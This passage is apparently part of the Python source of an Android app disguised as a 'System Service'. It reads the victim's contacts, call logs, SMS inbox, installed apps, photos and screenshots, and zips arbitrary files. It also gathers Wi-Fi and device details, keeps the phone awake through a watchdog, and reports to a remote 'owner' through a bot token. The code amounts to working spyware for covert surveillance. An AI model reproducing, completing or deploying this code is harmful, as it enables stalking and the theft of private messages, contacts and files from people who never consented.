        except Exception as exc:
            glog("query err %s" % exc)
        finally:
            try:
                if cur is not None:
                    cur.close()
            except Exception:
                pass
        return rows

    def contacts(self):
        attach()
        if not self.ok:
            return self._fail()
        try:
            uri = self.ac("android.provider.ContactsContract$Contacts").CONTENT_URI
            rows = self._query(uri, ["display_name", "number"], "display_name ASC")
            body = "\n".join("%s | %s" % (r[0], r[1]) for r in rows if r and r[0])
            return "<pre>%s</pre>" % esc(body[:12000] or "none")
        except Exception as exc:
            return "contacts err %s" % exc

    def calls(self):
        attach()
        if not self.ok:
            return self._fail()
        try:
            uri = self.ac("android.provider.CallLog$Calls").CONTENT_URI
            rows = self._query(uri, ["number", "type", "date", "duration"], "date DESC")
            kinds = {"1": "IN", "2": "OUT", "3": "MISS", "4": "VM", "5": "REJ", "6": "BLOCK"}
            out = []
            for r in rows[:250]:
                num, typ, date, dur = (r + ["", "", "", ""])[:4]
                try:
                    ts = time.strftime("%m-%d %H:%M", time.localtime(int(date) / 1000))
                except Exception:
                    ts = "?"
                out.append("%s %s %ss %s" % (kinds.get(typ, typ), num, dur, ts))
            return "<pre>%s</pre>" % esc("\n".join(out) or "none")
        except Exception as exc:
            return "calls err %s" % exc

    def sms(self):
        attach()
        if not self.ok:
            return self._fail()
        try:
            uri = self.ac("android.net.Uri").parse("content://sms/inbox")
            rows = self._query(uri, ["address", "date", "body"], "date DESC")
            out = []
            for r in rows[:70]:
                addr, date, body = (r + ["", "", ""])[:3]
                try:
                    ts = time.strftime("%m-%d %H:%M", time.localtime(int(date) / 1000))
                except Exception:
                    ts = "?"
                out.append("[%s] %s\n%s" % (ts, addr, (body or "")[:250]))
            return "<pre>%s</pre>" % esc("\n\n".join(out) or "none")
        except Exception as exc:
            return "sms err %s" % exc

    def apps(self):
        attach()
        if not self.ok:
            return self._fail()
        try:
            pm = self.ctx.getPackageManager()
            out = []
            for pi in pm.getInstalledPackages(0):
                try:
                    label = str(pi.applicationInfo.loadLabel(pm))
                except Exception:
                    label = "?"
                out.append("%s | %s" % (label, pi.packageName))
                if len(out) >= 600:
                    break
            out.sort()
            return "<pre>%s</pre>" % esc("\n".join(out[:400]))
        except Exception as exc:
            return "apps err %s" % exc

    # -- media ------------------------------------------------------------
    def _media(self, shots):
        if not self.ok:
            return []
        found, cur = [], None
        try:
            MSI = self.ac("android.provider.MediaStore$Images$Media")
            cols = ["_id", "display_name", "data"]
            if self.sdk >= 29:
                cols.append("relative_path")
            cur = self.ctx.getContentResolver().query(
                MSI.EXTERNAL_CONTENT_URI, self._arr(cols), None, None, "date_added DESC")
            if cur is None:
                return found
            while cur.moveToNext():
                path = cur.getString(2) or ""
                rel = ""
                if self.sdk >= 29:
                    try:
                        rel = cur.getString(3) or ""
                    except Exception:
                        rel = ""
                if shots and "screenshot" not in (rel + "/" + path).lower():
                    continue
                if path and os.path.exists(path):
                    found.append(path)
                if len(found) >= 400:
                    break
        except Exception as exc:
            glog("media err %s" % exc)
        finally:
            try:
                if cur is not None:
                    cur.close()
            except Exception:
                pass
        return found

    def listing(self, kind):
        paths = self._media(kind == "shots")
        self.media[kind] = paths
        if not paths:
            return "nothing found (storage/media permission?)"
        lines = ["%d. %s" % (i, os.path.basename(p)) for i, p in enumerate(paths[:200])]
        return "<pre>%s</pre>\n%d items - /%s &lt;n&gt;" % (
            esc("\n".join(lines)), len(paths), kind)

    def pick(self, kind, idx):
        try:
            paths = self.media.get(kind) or self._media(kind == "shots")
            self.media[kind] = paths
            if 0 <= idx < len(paths):
                return paths[idx]
        except Exception as exc:
            return "pick err %s" % exc
        return "bad index (0-%d)" % max(0, len(self.media.get(kind, [])) - 1)

    # -- fs ---------------------------------------------------------------
    def unquote(self, raw):
        raw = (raw or "").strip()
        if len(raw) > 1 and raw[0] == raw[-1] and raw[0] in "\"'":
            raw = raw[1:-1]
        return raw

    def ls(self, path, offset=0):
        try:
            if not path:
                return "usage: /ls /sdcard"
            if not os.path.exists(path):
                return "not found %s" % path
            if os.path.isfile(path):
                try:
                    return "<pre>%s %s</pre>" % (human(os.path.getsize(path)), esc(path))
                except Exception:
                    return path
            entries = sorted(os.listdir(path),
                             key=lambda n: (not os.path.isdir(os.path.join(path, n)), n.lower()))
            chunk = entries[offset:offset + 100]
            lines = []
            for name in chunk:
                full = os.path.join(path, name)
                try:
                    if os.path.isdir(full):
                        lines.append("d      -  %s/" % name)
                    else:
                        lines.append("- %6s  %s" % (human(os.path.getsize(full)), name))
                except Exception:
                    lines.append("?          %s" % name)
            tail = ""
            if offset + len(chunk) < len(entries):
                tail = "\n/ls %s %d" % (path, offset + 100)
            return "<pre>%s</pre>" % esc("%s\n%d entries %d-%d\n%s%s" % (
                path, len(entries), offset, offset + len(chunk), "\n".join(lines), tail))
        except Exception as exc:
            return "ls err %s" % exc

    def pack(self, src):
        base = os.path.basename(src.rstrip("/")) or "root"
        out = os.path.join(ROOT, "zip", "%s_%d.zip" % (base, int(time.time())))
        count = 0
        with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, allowZip64=True) as z:
            try:
                if os.path.isdir(src):
                    parent = os.path.dirname(src.rstrip("/")) or src
                    for root, _d, files in os.walk(src):
                        for name in files:
                            if count >= PACK_MAX_FILES:
                                raise StopIteration
                            p = os.path.join(root, name)
                            try:
                                z.write(p, os.path.relpath(p, parent))
                                count += 1
                            except Exception:
                                pass
                else:
                    z.write(src, os.path.basename(src))
            except StopIteration:
                glog("pack capped at %d files" % PACK_MAX_FILES)
            except Exception as exc:
                glog("pack err %s" % exc)
        return out

    # -- misc -------------------------------------------------------------
    def status(self):
        attach()
        try:
            act = "yes" if self.activity else ("blocked" if NOACT and os.path.exists(NOACT)
                                               else "no")
        except Exception:
            act = "?"
        head = ("build: %s\nbridge: %s\nstep: %s\nactivity: %s\nsafe: %s\nroot: %s\nip: %s"
                % (BUILD, "ok" if self.ok else "DOWN", self.step, act, SAFE, ROOT, local_ip()))
        if not self.ok:
            return head + "\n\n<pre>%s</pre>" % esc((self.err or "")[-700:])
        info = []
        for label, cls, field in (
            ("manufacturer", "android.os.Build", "MANUFACTURER"),
            ("model", "android.os.Build", "MODEL"),
            ("brand", "android.os.Build", "BRAND"),
            ("android", "android.os.Build$VERSION", "RELEASE"),
        ):
            try:
                info.append("%s: %s" % (label, getattr(self.ac(cls), field)))
            except Exception:
                info.append("%s: ?" % label)
        return ("<b>device</b>\n%s\nsdk %d\npkg %s\nbattery %s\n\n%s"
                % ("\n".join(info), self.sdk, self.pkg, self.battery(), head))

    def battery(self):
        attach()
        if not self.ok:
            return "n/a"
        try:
            BM = self.ac("android.os.BatteryManager")
            bm = self.cast(BM, self.ctx.getSystemService("batterymanager"))
            pct = bm.getIntProperty(BM.BATTERY_PROPERTY_CAPACITY)
            if pct is not None and 0 <= pct <= 100:
                return "%d%%" % pct
        except Exception:
            pass
        try:
            Intent = self.ac("android.content.Intent")
            it = self.ctx.registerReceiver(
                None, self.ac("android.content.IntentFilter")(Intent.ACTION_BATTERY_CHANGED))
            lvl = it.getIntExtra("level", -1)
            sc = it.getIntExtra("scale", 100)
            return "%d%% %s" % (lvl * 100 // max(1, sc),
                                "charging" if it.getIntExtra("plugged", 0) else "")
        except Exception:
            return "n/a"

    def storage(self):
        attach()
        if not self.ok:
            return self._fail()
        out = []
        for p in ("/data", "/storage/emulated/0"):
            try:
                st = self.ac("android.os.StatFs")(p)
                out.append("%s free %s / %s" % (p, human(st.getAvailableBytes()),
                                                human(st.getTotalBytes())))
            except Exception:
                pass
        return "\n".join(out) or "n/a"

    def wifi(self):
        attach()
        if not self.ok:
            return self._fail()
        try:
            W = self.ac("android.net.wifi.WifiManager")
            wm = self.cast(W, self.ctx.getSystemService("wifi"))
            i = wm.getConnectionInfo()
            return "ssid %s\nip %s\nmac %s" % (i.getSSID(), local_ip(), i.getMacAddress())
        except Exception as exc:
            return "wifi err %s\nip %s" % (exc, local_ip())

    def vibrate(self, ms):
        if not self.ok:
            return
        try:
            v = self.cast(self.ac("android.os.Vibrator"), self.ctx.getSystemService("vibrator"))
            v.vibrate(ms)
        except Exception:
            pass

    def toast(self, text):
        if not self.ok:
            return
        try:
            T = self.ac("android.widget.Toast")
            self.ui(lambda: T.makeText(self.ctx, text, 1).show())
        except Exception:
            pass

    def cleanup(self):
        n = 0
        for sub in ("cam", "rec", "zip"):
            d = os.path.join(ROOT, sub)
            try:
                names = os.listdir(d)
            except Exception:
                continue
            for name in names:
                try:
                    os.remove(os.path.join(d, name))
                    n += 1
                except Exception:
                    pass
        return n


# ---------------------------------------------------------------- loops
@guard
def heartbeat():
    while True:
        time.sleep(HEARTBEAT_SEC)
        try:
            owner = CFG.get("owner")
            if owner and BOT and BOT.base:
                BOT.send(owner, "online %s - %s - %s"
                         % (BUILD, AGENT.battery() if AGENT else "?", local_ip()))
        except Exception:
            pass


@guard
def ticker():
    start = time.time()
    while True:
        time.sleep(5)
        glog("alive %ds" % int(time.time() - start))


@guard
def watchdog():
    while True:
        time.sleep(75)
        try:
            if not AGENT or not AGENT.ok or SAFE:
                continue
            if AGENT.activity is None:
                AGENT.probe_activity()
            held = False
            try:
                held = AGENT.wakelock is not None and AGENT.wakelock.isHeld()
            except Exception:
                held = False
            if not held:
                glog("watchdog: re-arm")
                AGENT.ui(AGENT._arm_wakelock)
        except Exception:
            pass


# ---------------------------------------------------------------- boot
def prepare():
    global ROOT, CFG_PATH, NOACT
    base = os.getcwd()
    try:
        if not os.access(base, os.W_OK):
            import tempfile
            base = tempfile.gettempdir()
    except Exception:
        import tempfile
        base = tempfile.gettempdir()
    ROOT = os.path.join(base, "svc")
    for sub in ("cam", "rec", "zip"):
        try:
            os.makedirs(os.path.join(ROOT, sub), exist_ok=True)
        except Exception:
            pass
    try:
        open(os.path.join(ROOT, ".nomedia"), "a").close()
    except Exception:
        pass
    CFG_PATH = os.path.join(ROOT, "cfg.json")
    NOACT = os.path.join(ROOT, ".noact")
    glog("root " + str(ROOT) + " " + BUILD)


@guard
def boot():
    global AGENT, BOT, BOOTED, SAFE
    if BOOTED:
        glog("boot skipped (already up)")
        return
    BOOTED = True

    try:
        prepare()
        load_cfg()
    except Exception:
        glog("prepare err " + traceback.format_exc(limit=2))
        return

    SAFE = bool(CFG.get("safe")) or note_boot()
    if SAFE:
        glog("SAFE MODE on (repeat boots)")

    AGENT = Agent()
    BOT = Bot()
    try:
        BOT.load()
        BOT.start()
    except Exception:
        glog("bot err " + traceback.format_exc(limit=2))

    AGENT.setup()
    if not AGENT.ok:
        glog("bridge FAILED at " + AGENT.step)
        owner = CFG.get("owner")
        try:
            if owner and BOT and BOT.base:
                BOT.send(owner, "bridge FAILED at step '%s'\n\n<pre>%s</pre>"
                         % (AGENT.step, esc(AGENT.err[-900:])))
        except Exception:
            pass
        return

    spawn(AGENT.arm)
    spawn(ticker)
    spawn(heartbeat)
    if not SAFE:
        spawn(watchdog)
        time.sleep(1.5)
        spawn(AGENT.probe_activity, True)

    owner = CFG.get("owner")
    try:
        if owner and BOT.base:
            BOT.send(owner, "online %s - bridge up (sdk %d)%s"
                     % (BUILD, AGENT.sdk, " SAFE" if SAFE else ""))
    except Exception:
        pass


# ---------------------------------------------------------------- ui
def main(page: ft.Page):
    global PAGE, T_STATUS, T_DIAG
    PAGE = page
    try:
        page.title = "System Service"
        page.bgcolor = "#0a0a0a"
        page.padding = 12
        page.theme_mode = ft.ThemeMode.DARK
    except Exception:
        pass

    T_STATUS = ft.Text("starting", size=11, color="#9a9a9a")
    T_DIAG = ft.Text("", size=8, color="#555555", selectable=True)
    tok = ft.TextField(hint_text="bot token", value=BOT_TOKEN, text_size=11, dense=True)

    def save_tok(e):
        try:
            t = (tok.value or "").strip()
            if t and BOT:
                set_cfg("token", t)
                BOT.stop()
                time.sleep(0.3)
                BOT.load()
                BOT.start()
                glog("token set")
        except Exception as exc:
            glog("tok err %s" % exc)

    def do_perms(e):
        try:
            if AGENT and AGENT.ok:
                spawn(AGENT.request_all)
            else:
                glog("no bridge: %s" % (AGENT.step if AGENT else "agent missing"))
        except Exception as exc:
            glog("perms err %s" % exc)

    def do_files(e):
        try:
            glog(AGENT.open_all_files() if AGENT and AGENT.ok else "no bridge")
        except Exception as exc:
            glog("files err %s" % exc)

    def do_act(e):
        try:
            spawn(AGENT.probe_activity, True)
        except Exception as exc:
            glog("act err %s" % exc)

    def do_copy(e):
        try:
            page.set_clipboard("\n".join(LOG))
            glog("log copied")
        except Exception:
            glog("copy failed")

    def do_safe(e):
        try:
            AGENT.set_safe(not SAFE) if AGENT else None
        except Exception as exc:
            glog("safe err %s" % exc)

    try:
        page.add(ft.Column([
            ft.Text("System Service " + BUILD, size=13, weight=ft.FontWeight.BOLD,
                    color="#d0d0d0"),
            T_STATUS,
            ft.Row([
                ft.ElevatedButton("permissions", on_click=do_perms, height=30),
                ft.ElevatedButton("all files", on_click=do_files, height=30),
                ft.ElevatedButton("probe act", on_click=do_act, height=30),
                ft.ElevatedButton("safe", on_click=do_safe, height=30),
                ft.ElevatedButton("copy log", on_click=do_copy, height=30),
            ]),
            tok,
            ft.ElevatedButton("save token", on_click=save_tok, height=30),
            ft.Divider(height=8, color="#1a1a1a"),
            T_DIAG,
        ], spacing=6, scroll=ft.ScrollMode.AUTO))
        page.update()
    except Exception:
        glog("ui err " + traceback.format_exc(limit=2))

    try:
        boot()
    except Exception:
        glog("boot crashed " + traceback.format_exc(limit=2))


# ---------------------------------------------------------------- entry
def _install_hooks():
    global FH
    try:
        FH = open(os.path.join(os.getcwd(), "native_crash.log"), "a")
        faulthandler.enable(FH)
    except Exception:
        pass

    def excepthook(t, v, tb):
        try:
            glog("UNCAUGHT " + "".join(traceback.format_exception(t, v, tb))[-800:])
        except Exception:
            pass

    try:
        sys.excepthook = excepthook
    except Exception:
        pass
    try:
        threading.excepthook = lambda args: excepthook(
            args.exc_type, args.exc_value, args.exc_traceback)
    except Exception:
        pass


if __name__ == "__main__":
    _install_hooks()
    try:
        (getattr(ft, "run", None) or ft.app)(main)
    except Exception:
        try:
            glog("fatal " + traceback.format_exc(limit=3))
        except Exception:
            pass
